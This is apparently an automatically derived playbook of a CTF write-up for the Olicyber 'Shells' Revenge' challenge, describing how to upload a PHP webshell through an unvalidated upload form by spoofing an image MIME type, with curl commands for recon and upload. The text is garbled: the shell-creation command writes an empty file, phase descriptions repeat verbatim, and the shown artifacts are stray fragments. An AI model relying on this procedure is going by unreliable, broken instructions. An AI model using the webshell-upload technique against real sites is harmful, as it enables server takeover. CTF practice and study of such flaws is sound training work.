# Shells' Revenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C2B8E7CFE88C404A`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/22 - ShellsRevenge/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/22%20-%20ShellsRevenge/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

It's time to put an end to Super Mario's tyranny! Koopa brothers, reclaim your freedom. Power to the shells! The flag is located at /flag.txt Site: http://shellrevenge.challs.olicyber.it The goal is to read the /flag.txt file on the remote server.

## Concept

The server runs PHP 7.4 on Apache and does not validate uploaded file extensions or content. It's possible to upload a .php webshell that will be executed by the server.

## Objective

Reproduce the documented solution for Shells' Revenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Initial reconnaissance
- 1. Initial reconnaissance (command 2)
- 3. Exploit
- 3. Exploit (command 2)

## Tools

curl, file

## Phases

### recon: 1. Initial reconnaissance

Inspect the main page with curl: Relevant headers returned: The HTML body contains a file upload form:

```bash
curl -v http://shellrevenge.challs.olicyber.it
```

**Expected:** Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33

### recon: 1. Initial reconnaissance (command 2)

Inspect the main page with curl: Relevant headers returned: The HTML body contains a file upload form:

Documented artifact:

		
		Invia

**Expected:** Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33

### exploitation: 3. Exploit

Create a simple webshell: Upload the webshell (spoofing an image MIME type): Server response: The file is stored under /uploads/ in a randomly named MD5-like directory. Execute remote commands to read the flag:

```bash
echo '' > shell.php
```

### exploitation: 3. Exploit (command 2)

Create a simple webshell: Upload the webshell (spoofing an image MIME type): Server response: The file is stored under /uploads/ in a randomly named MD5-like directory. Execute remote commands to read the flag:

```bash
curl -s -X POST "http://shellrevenge.challs.olicyber.it/index.php" \
	-F "file=@shell.php;type=image/gif" \
	-F "submit=Invia"
```

### exploitation: 3. Exploit (command 3)

Create a simple webshell: Upload the webshell (spoofing an image MIME type): Server response: The file is stored under /uploads/ in a randomly named MD5-like directory. Execute remote commands to read the flag:

Documented artifact:
Upload completed!
	Go

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/22 - ShellsRevenge/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/22%20-%20ShellsRevenge/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
